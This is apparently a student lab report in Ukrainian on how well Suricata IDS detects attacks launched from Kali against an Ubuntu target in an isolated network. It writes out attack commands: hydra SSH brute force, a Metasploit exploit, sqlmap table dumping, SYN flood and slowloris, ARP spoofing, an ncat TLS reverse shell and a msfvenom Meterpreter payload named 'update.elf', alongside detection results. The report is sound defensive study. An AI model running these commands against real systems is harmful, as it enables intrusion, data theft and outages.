# Завдання 2: Детекція атак у Suricata (Kali → Ubuntu 24.04)

## Опис стенду та параметри віртуальних машин

Лабораторна робота виконується у VirtualBox на двох віртуальних машинах, об'єднаних в ізольовану внутрішню мережу `intnet` (`192.168.56.0/24`). Обидві ВМ також мають перший адаптер `Bridged Adapter` для завантаження пакетів та оновлення сигнатур.

| Роль | ОС | Ресурси | Мережа (`Bridged`) | Мережа (`intnet`) |
| --- | --- | --- | --- | --- |
| Атакуючий | Kali Linux 2026.3 | 8192 MB RAM, 4 vCPU, 80 GB | `eth0`: `192.168.1.109/24` | `eth1`: `192.168.56.11/24` |
| Ціль + сенсор | Ubuntu 24.04 | 4096 MB RAM, 2 vCPU, 50 GB | `enp0s3`: `192.168.1.41/24` | `enp0s8`: `192.168.56.12/24` |

## Встановлення та налаштування Suricata на Ubuntu 24.04 LTS

```bash
sudo add-apt-repository ppa:oisf/suricata-stable
sudo apt update
sudo apt install -y suricata jq
```

Визначаємо інтерфейс внутрішньої мережі цілі (`enp0s8` — `192.168.56.12/24`) та прописуємо цільову мережу в `HOME_NET` і інтерфейс у секції `af-packet` у `/etc/suricata/suricata.yaml`:

```bash
ip a
sudo nano /etc/suricata/suricata.yaml
```

```yaml
vars:
  address-groups:
    HOME_NET: "[192.168.56.0/24]"

af-packet:
  - interface: enp0s8
```

<img width="1271" height="289" alt="image" src="https://github.com/user-attachments/assets/28508f53-621e-43c9-8d20-98f89ac0fce0" />
<img width="1270" height="454" alt="image" src="https://github.com/user-attachments/assets/7e715ab6-eae7-4d98-ba23-f697550352cc" />

Оновлюємо набір правил Emerging Threats Open, перевіряємо конфігурацію та запускаємо Suricata в IDS-режимі через `systemd`:

```bash
sudo suricata-update
sudo suricata -T -c /etc/suricata/suricata.yaml -v
sudo systemctl enable --now suricata
sudo systemctl status suricata
```

<img width="1144" height="197" alt="image" src="https://github.com/user-attachments/assets/dd348ca9-0e4b-4a46-8046-33d1a433b537" />

Моніторинг алертів у реальному часі ведеться через `fast.log` або структурований `eve.json` за допомогою `jq`:

```bash
sudo tail -f /var/log/suricata/fast.log
```

```bash
sudo tail -f /var/log/suricata/eve.json | jq 'select(.event_type=="alert")'
```

<img width="1295" height="256" alt="image" src="https://github.com/user-attachments/assets/12c6c6f3-1f8e-4eea-bcf5-74ef3bb6b103" />

## Атака 1 — Розвідка: Nmap сканування

З вузла Kali Linux (`192.168.56.11`) виконується розвідка цільової машини Ubuntu 24.04 (`192.168.56.12`) у двох режимах: спочатку сканування портів, версій сервісів та ОС (`-sS -sV -O -T4`), а потім повне агресивне сканування всіх 65535 портів (`-sS -A -T4 -p-`):

```bash
nmap -sS -sV -O -T4 192.168.56.12
```

<img width="1562" height="363" alt="image" src="https://github.com/user-attachments/assets/21467e2f-37a5-41ce-8ece-4d34e7c90c1a" />

```bash
nmap -sS -A -T4 -p- 192.168.56.12
```

<img width="1562" height="424" alt="image" src="https://github.com/user-attachments/assets/4d27d1cf-ec20-4c44-a7e6-57e0d36cb197" />

**Детекція в Suricata:** під час сканування фіксуються алерти декодерів протоколів та TCP/ICMP-параметрів (`SURICATA Applayer Mismatch protocol both directions`, `SURICATA ICMPv4 unknown code`, `SURICATA TCP wscale over maximum`), а при повному скануванні `-A -p-` додатково з'являється `SURICATA Applayer Detect protocol only one direction`. Частина сигнатур сканування в ET Open вимкнена/закоментована за замовчуванням, тож детекція відбулася через декодери протоколів і аномальні параметри пакетів.

**Висновок:** обидва сканування залишають помітні сліди в `fast.log` (`192.168.56.11` → `192.168.56.12`), але повний прогін `-sS -A -T4 -p-` охоплює весь діапазон портів і генерує ширший набір протокольних аномалій. Навіть без спрацювання окремих правил категорії `scan` сенсор фіксує нетипову поведінку зондів у мережевому трафіку.

## Атака 2 — Брутфорс SSH (Hydra)

З вузла Kali Linux (`192.168.56.11`) виконується перебір паролів по SSH (`port 22`) проти цілі Ubuntu 24.04 (`192.168.56.12`) зі словником `rockyou.txt` (`-t 16 -f -v` для прискорення та фіксації подій):

```bash
hydra -l ubuntu -P /usr/share/wordlists/rockyou.txt ssh://192.168.56.12 -t 16 -f -v
```

<img width="1559" height="485" alt="image" src="https://github.com/user-attachments/assets/98ed9365-de36-458e-9c54-8c2b8435dd95" />

**Детекція в Suricata:** під час інтенсивного перебору з'являються алерти декодерів (`SURICATA SSH invalid banner`, `SURICATA Applayer Detect protocol only one direction`). Для надійного виявлення частоти спроб підключення додано власне `threshold`-правило у `local.rules` (`sid:1000001`), яке реагує на серію SYN-пакетів на порт `22` з одного джерела (10 пакетів за 30 секунд):

```suricata
alert tcp any any -> $HOME_NET 22 (msg:"CUSTOM SSH Bruteforce Attempt"; flow:to_server; flags:S; threshold:type both, track by_src, count 10, seconds 30; classtype:attempted-recon; sid:1000001; rev:1;)
```

<img width="1492" height="35" alt="image" src="https://github.com/user-attachments/assets/ce029bdb-d563-4dc7-bd1f-5f992c59a8ca" />

**Висновок:** оскільки SSH-сесія зашифрована, Suricata не перевіряє вміст паролів, але фіксує аномалії протоколу при масових підключеннях і дозволяє задати чіткий часовий поріг спрацювання через `threshold`-правило (`sid:1000001`).

## Атака 3 — Експлуатація вразливості (vsftpd 2.3.4 backdoor)

З вузла Kali Linux (`192.168.56.11`) проти цільової машини Ubuntu 24.04 (`192.168.56.12`, порт `21`) було запущено модуль `exploit/unix/ftp/vsftpd_234_backdoor` у `msfconsole` із увімкненим `ForceExploit true`:

```bash
msfconsole -q
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.56.12
set LHOST 192.168.56.11
set ForceExploit true
run
```

<img width="1564" height="122" alt="image" src="https://github.com/user-attachments/assets/d3032818-465c-479f-891e-f8ed352c74af" />

**Детекція в Suricata:** нових алертів у `fast.log` зафіксовано не було. Сервіс `vsftpd` повернув помилку `cannot locate user specified in 'ftp_username':ftp`, сесію не створено, а відповідні сигнатури виявлення бекдору в поточному наборі правил не спрацювали.

**Висновок:** навіть при запуску відомого модуля експлуатації атака може не досягти мети через невідповідність середовища або налаштувань сервісу (`ftp_username`). Водночас відсутність сесії та відсутність алертів у IDS показують, що не кожна спроба атаки завершується компрометацією або залишає сигнатурний алерт у журналі.

## Атака 4 — SQL injection (sqlmap)

На цільовому вузлі Ubuntu 24.04 (`192.168.56.12`) у Docker розгорнуто навчальний вебзастосунок DVWA на порту `80` (рівень безпеки `low`), а доступ до інтерфейсу з основного ПК організовано через SSH-тунель (`8080` -> `127.0.0.1:80`) щоб скористатися браузером для виконання завдання.

З вузла Kali Linux (`192.168.56.11`) виконано пошук та експлуатацію SQL-ін'єкції у GET-параметрі `id` за допомогою `sqlmap` з передачею `PHPSESSID` та `security=low`, після чого виконано дамп таблиці `users` із бази даних `dvwa`:

```bash
sqlmap -u "[http://192.168.56.12/vulnerabilities/sqli/?id=1&Submit=Submit](http://192.168.56.12/vulnerabilities/sqli/?id=1&Submit=Submit)" \
  --cookie="PHPSESSID=ir8l71buq63qd7ktf6dmu48rk6; security=low" \
  --batch --dbs

sqlmap -u "[http://192.168.56.12/vulnerabilities/sqli/?id=1&Submit=Submit](http://192.168.56.12/vulnerabilities/sqli/?id=1&Submit=Submit)" \
  --cookie="PHPSESSID=ir8l71buq63qd7ktf6dmu48rk6; security=low" \
  --batch -D dvwa -T users --dump
```

Атака з боку клієнта пройшла успішно: підтверджено вразливість параметра `id`, отримано список баз даних (`dvwa`, `information_schema`) та вивантажено 5 записів із таблиці `dvwa.users` (`admin`, `gordonb`, `1337`, `pablo`, `smithy`) із підбором паролів за хешами.

<img width="895" height="189" alt="image" src="https://github.com/user-attachments/assets/4e5e11e7-a07c-41a5-904c-81b12905cc44" />
<img width="1280" height="260" alt="image" src="https://github.com/user-attachments/assets/0afd0f04-d504-476e-b5e7-d56de3125df4" />

**Детекція в Suricata:** нових алертів на атаку SQL-ін'єкції в логах Suricata зафіксовано не було — ані до, ані після розкоментування окремих знайдених правил у `/var/lib/suricata/rules/suricata.rules` та перезапуску служби. У початковому стані стенда правила в наборі здебільшого закоментовані за замовчуванням, а перевірка самих сигнатур показала, що знайдені правила орієнтовані на певні умови/відповіді сервера і не збіглися з фактичними запитами та відповідями під час експлуатації DVWA.

**Висновок:** успішне виконання атаки (`sqlmap`) і відсутність алертів у IDS демонструють практичне обмеження сигнатурного виявлення: якщо потрібні правила вимкнені за замовчуванням або умови їх спрацювання не збігаються з реальним вектором атаки та відповіддю сервера, подія може не з'явитися в журналі алертів, навіть коли атака досягла мети.

## Атака 5 — Веб directory bruteforce (gobuster)

З вузла Kali Linux (`192.168.56.11`) проти вебсервера на цільовій машині Ubuntu 24.04 (`192.168.56.12`, порт `80`) виконано перебір директорій та файлів за допомогою `gobuster` зі словником `/usr/share/wordlists/dirb/common.txt` у 50 потоків (`-t 50`):

```bash
gobuster dir -u [http://192.168.56.12](http://192.168.56.12) \
  -w /usr/share/wordlists/dirb/common.txt \
  -t 50 -x php,html,txt
```

<img width="586" height="680" alt="image" src="https://github.com/user-attachments/assets/f3e82076-5de1-4683-8ad7-8c379e5e966a" />
<img width="1542" height="604" alt="image" src="https://github.com/user-attachments/assets/1b53062e-9757-4d79-af07-570bffe5d112" />

**Детекція в Suricata:** замість специфічних сигнатур на User-Agent `gobuster` або серію `404`-відповідей (`2016535` / `2024766` із методички) у журналі зафіксовано алерти рівня декодерів протоколу та TCP-потоку (`Classification: Generic Protocol Command Decode`, `Priority: 3`) за напрямком `192.168.56.12:80 -> 192.168.56.11`: `SURICATA HTTP Response excessive header repetition` (`sid:2221036`), `SURICATA HTTP unable to match response to request` (`sid:2221010`) та `SURICATA STREAM Packet with invalid timestamp` (`sid:2210044`). Відповідні сигнатури ET Open у поточному наборі правил стенда або неактивні, або не спрацювали.

**Висновок:** багатопотоковий перебір шляхів (`-t 50`) створює інтенсивний HTTP/TCP-обмін, який здатний викликати аномалії зіставлення запитів і відповідей, повторення заголовків та часових міток TCP-потоку на рівні декодерів Suricata. Водночас для прямої ідентифікації саме directory bruteforce за User-Agent або частотою `404` необхідні увімкнені або додатково налаштовані відповідні правила виявлення.

## Атака 6 — DoS (hping3 SYN flood / Slowloris)

З вузла Kali Linux (`192.168.56.11`) проти цільового вузла Ubuntu 24.04 (`192.168.56.12`, порт `80`) виконано DoS-тестування з використанням `hping3` (SYN flood у режимі `--flood` із випадковою адресою джерела `--rand-source`) та `slowloris`:

```bash
sudo hping3 -S -p 80 --flood --rand-source 192.168.56.12
slowloris 192.168.56.12 -p 80
```

<img width="1562" height="636" alt="image" src="https://github.com/user-attachments/assets/a649dcae-1977-40c8-a81d-10e9f400e80b" />
<img width="1563" height="605" alt="image" src="https://github.com/user-attachments/assets/355d98cd-b7ba-48db-bc2d-0439228901e6" />

**Детекція в Suricata:** під час SYN flood (`hping3 --flood --rand-source`) зафіксовано масові спрацювання правил `ET DROP Spamhaus DROP Listed Traffic Inbound` (`sid:2400004`, `2400065`, `2400032` та ін., `Priority: 2`, `Classification: Misc Attack`) на `192.168.56.12:80` з випадкових IP-адрес, які потрапили до списків Spamhaus DROP. Під час роботи `slowloris` у логах з'явилися події `SURICATA HTTP Request excessive header repetition` (`sid:2221035`, `Classification: Generic Protocol Command Decode`, `Priority: 3`) за напрямком `192.168.56.11 -> 192.168.56.12:80`. Очікувані за методичкою сигнатури `2200003` та `2210013` у поточному наборі правил не спрацювали.

**Висновок:** під час DoS-атак Suricata фіксує події за тими правилами й декодерами, умови яких збігаються з поточним трафіком — зокрема за списками блокування (`ET DROP`) при випадковому спуфінгу IP (`--rand-source`) та на рівні HTTP-декодера (`sid:2221035`) при повторюваних заголовках запитів у Slowloris. Відсутність специфічних DoS-сигнатур із методички (`2200003`, `2210013`) показує, що детекція залежить від активного набору правил і патерну трафіку, а сама IDS у режимі виявлення лише реєструє інциденти без активного блокування з'єднань.

## Атака 7 (опційно) — ARP spoofing / MitM (Bettercap)

З вузла Kali Linux (`192.168.56.11`, інтерфейс `eth1`) виконано перевірку ARP spoofing / MitM проти цільового вузла Ubuntu 24.04 (`192.168.56.12`) у мережі `192.168.56.0/24` за допомогою `bettercap`:

```bash
sudo bettercap -iface eth1
> net.probe on
> set arp.spoof.targets 192.168.56.12
> set arp.spoof.internal true
> arp.spoof on
> net.sniff on
```

<img width="1562" height="154" alt="image" src="https://github.com/user-attachments/assets/48cac63e-c791-4c6c-ada2-120e3140e4e1" />

**Детекція в Suricata:** очікувані за методичкою сигнатури на ARP spoofing (`2200074` / `2600015`) у журналі не з'явилися. Натомість після розкоментування правил у журналі зафіксовано спрацювання інших сигнатур і декодерів на мережевий/multicast/IPv6 та локальний трафік: `ET EXPLOIT Possible CVE-2020-11899 Multicast out-of-bound read` (`sid:2030387`, `Priority: 1`) по `{IPv6-ICMP}`, `ET INFO Reserved Internal IP Traffic` (`sid:2002752`, `Priority: 2`) по `{UDP}` (`192.168.56.11 -> 192.168.56.12:137`) та `{ICMP}` (`192.168.56.12 -> 192.168.56.11`), а також події декодерів `SURICATA IPv4 padding required` (`sid:2200007`) і `SURICATA zero length padN option` (`sid:2200094`).

**Висновок:** навіть після розкоментування доступних правил Suricata фіксує переважно супутні мережеві, multicast/IPv6-події та інформаційні сповіщення про локальний трафік, тоді як цільові алерти саме на ARP spoofing з методички не спрацьовують. Це підтверджує, що практична детекція залежить від наявності та специфіки конкретних сигнатур у наборі правил, а також від особливостей мережевого трафіку та конфігурації сенсора.

## Бонус — атака, яку Suricata не побачить

Мета цього кроку — показати, що сигнатурний IDS аналізує відомі патерни трафіку і без TLS-інспекції, поведінкової аналітики чи відповідних сигнатур не піднімає алертів на зашифровані сесії або змінені/замасковані сценарії.

### Варіант A — реверс-шелл через TLS-тунель (`ncat --ssl`)

На вузлі Kali Linux (`192.168.56.11`) генерується самопідписаний сертифікат і запускається TLS-слухач на порту `443`, а з вузла Ubuntu 24.04 (`192.168.56.12`) ініціюється підключення з передачею оболонки `/bin/bash`:

```bash
# На Kali (192.168.56.11):
openssl req -x509 -newkey rsa:2048 -keyout key.pem -out cert.pem -days 1 -nodes -subj "/CN=update.local"
ncat --ssl -lvp 443 --ssl-cert cert.pem --ssl-key key.pem

# На Ubuntu (192.168.56.12):
ncat --ssl 192.168.56.11 443 -e /bin/bash
```

<img width="1536" height="40" alt="image" src="https://github.com/user-attachments/assets/bd9f70c3-8fb8-467f-92de-1b0071ea1889" />

**Детекція в Suricata:** сигнатурних алертів на сам реверс-шелл та команди в сесії не зафіксовано — у журналі з'являлися лише записи `ET INFO Reserved Internal IP Traffic` (`sid:2002752`, `Priority: 2`) між `192.168.56.12:45322` та `192.168.56.11:443`.

### Варіант B — пейлоад через HTTPS (`msfvenom` + `reverse_https`)

На вузлі Kali Linux (`192.168.56.11`) виконано генерацію бінарного файлу `update.elf` з модулем `linux/x64/meterpreter/reverse_https` (`LHOST=192.168.56.11`, `LPORT=443`):

```bash
msfvenom -p linux/x64/meterpreter/reverse_https LHOST=192.168.56.11 LPORT=443 -f elf -o update.elf
```

<img width="1543" height="95" alt="image" src="https://github.com/user-attachments/assets/c4d5d349-f767-46b5-adf3-7dedfd728ae5" />

**Детекція в Suricata:** цільових сигнатурних алертів на сам Meterpreter або `reverse_https` не з'явилося. У журналі зафіксовано лише `ET INFO Reserved Internal IP Traffic` (`sid:2002752`, `Priority: 2`) та події TCP-декодера потоку `SURICATA STREAM FIN recv but no session` (`sid:2210037`, `Priority: 3`) і `SURICATA STREAM RST recv but no session` (`sid:2210041`, `Priority: 3`) по `{TCP}` між `192.168.56.11:443` та `192.168.56.12:45322`.

### Чому Suricata мовчить та загальний висновок

* Сигнатурний рушій зіставляє відомі патерни/байти з базою правил: без відповідної сигнатури або при інкапсуляції/шифруванні трафіку (TLS/HTTPS) вміст сесії недоступний для зіставлення без TLS-інспекції.
* Навіть метадані TLS-з'єднання (SNI, сертифікати, відбитки) самі по собі не дають автоматичного сигнатурного алерту без окремих правил чи аналізу.
* **Загальний висновок:** IDS/IPS (навіть із розкоментованим набором правил) — лише один шар підходу **Defense in Depth**. Він добре виявляє відкриті та характерні мережеві/протокольні патерни, але не замінює TLS-інспекцію, контроль на рівні хосту (EDR/аудит системи), поведінкову аналітику, мережеву сегментацію та принцип найменших привілеїв.

## Підсумкова таблиця результатів та висновки

| № | Атака | Інструмент / команда | SID / назва алерту Suricata (фактичні) | Задетектовано? | Коментар |
| --- | --- | --- | --- | --- | --- |
| 1 | Nmap-сканування | `nmap -sS -sV -O -T4`, `nmap -sS -A -T4 -p-` | `SURICATA Applayer Mismatch protocol both directions`, `SURICATA ICMPv4 unknown code`, `SURICATA TCP wscale over maximum`, `SURICATA Applayer Detect protocol only one direction` | Так (через декодери) | Специфічні правила сканування не спрацювали, але протокольні та TCP/ICMP декодери зафіксували аномальний трафік сканування |
| 2 | Брутфорс SSH | `hydra -l ubuntu -P ... ssh://...` | `SURICATA SSH invalid banner`, `SURICATA Applayer Detect protocol only one direction`, `sid:1000001` (`CUSTOM SSH Bruteforce Attempt`) | Так | Вміст SSH зашифрований, але частоту SYN-підключень зафіксовано власним `threshold`-правилом (`sid:1000001`) |
| 3 | Експлуатація вразливості (`vsftpd` 2.3.4) | `msfconsole` (`vsftpd_234_backdoor`) | — | Ні | Експлуатація не відбулася через помилку конфігурації `vsftpd` (`ftp_username`), сигнатурні алерти в `fast.log` відсутні |
| 4 | SQL injection | `sqlmap` (`--batch`, `--dbs`, `-D dvwa -T users --dump`) | — | Ні | Атака на DVWA пройшла успішно, але цільові алерти SQLi в журналі не з'явилися (правила вимкнені за замовчуванням або умови не збіглися з запитами/відповідями) |
| 5 | Веб directory bruteforce | `gobuster dir -t 50 -x php,html,txt` | `sid:2221036` (`HTTP Response excessive header repetition`), `sid:2221010` (`HTTP unable to match response to request`), `sid:2210044` (`STREAM Packet with invalid timestamp`) | Так (через декодери) | Очікувані сигнатури на User-Agent / `404` не з'явилися, натомість інтенсивний HTTP/TCP-обмін викликав алерти декодерів протоколу й потоку |
| 6 | DoS (SYN flood / Slowloris) | `hping3 -S -p 80 --flood --rand-source`, `slowloris` | `sid:2400004`, `2400065`, `2400032` (`ET DROP Spamhaus DROP Listed Traffic Inbound`), `sid:2221035` (`SURICATA HTTP Request excessive header repetition`) | Так | SYN flood із випадкових IP дав масові спрацювання `ET DROP`, а Slowloris — алерт HTTP-декодера (`sid:2221035`); сигнали `2200003`/`2210013` не з'явилися |
| 7 | ARP spoofing / MitM | `bettercap` (`arp.spoof on`, `net.sniff on`) | `sid:2030387` (`Possible CVE-2020-11899`), `sid:2002752` (`Reserved Internal IP Traffic`), `sid:2200007`, `sid:2200094` | Частково (супутні алерти) | Цільові сигнатури ARP spoofing (`2200074` / `2600015`) не спрацювали; після розкоментування правил з'явилися супутні мережеві/IPv6/інфо-події |
| 8 (бонус) | Реверс-шелл / пейлоад через TLS/HTTPS | `ncat --ssl` / `msfvenom` (`reverse_https`) | `sid:2002752` (`Reserved Internal IP Traffic`), `sid:2210037` (`STREAM FIN recv but no session`), `sid:2210041` (`STREAM RST recv but no session`) | Ні | Сигнатурних алертів на реверс-шел чи Meterpreter немає, оскільки зашифрований трафік не аналізується з розшифруванням на сенсорі |

### Висновки

Експеримент показав, що сигнатурний IDS Suricata добре виявляє відкриті та інтенсивні мережеві чи протокольні аномалії — часто через вбудовані декодери протоколів/потоків або задані порогові (`threshold`) правила. Водночас ефективність виявлення сильно залежить від активності та специфіки правил у наборі, а також від умов роботи сенсора. Сигнатурний аналіз без TLS-інспекції не розкриває вміст зашифрованих сесій і не гарантує виявлення модифікованих чи прихованих атак. Тому IDS слід використовувати лише як один з елементів багаторівневого захисту (Defense in Depth) разом із контролем кінцевих точок, сегментацією мережі та поведінковою аналітикою.
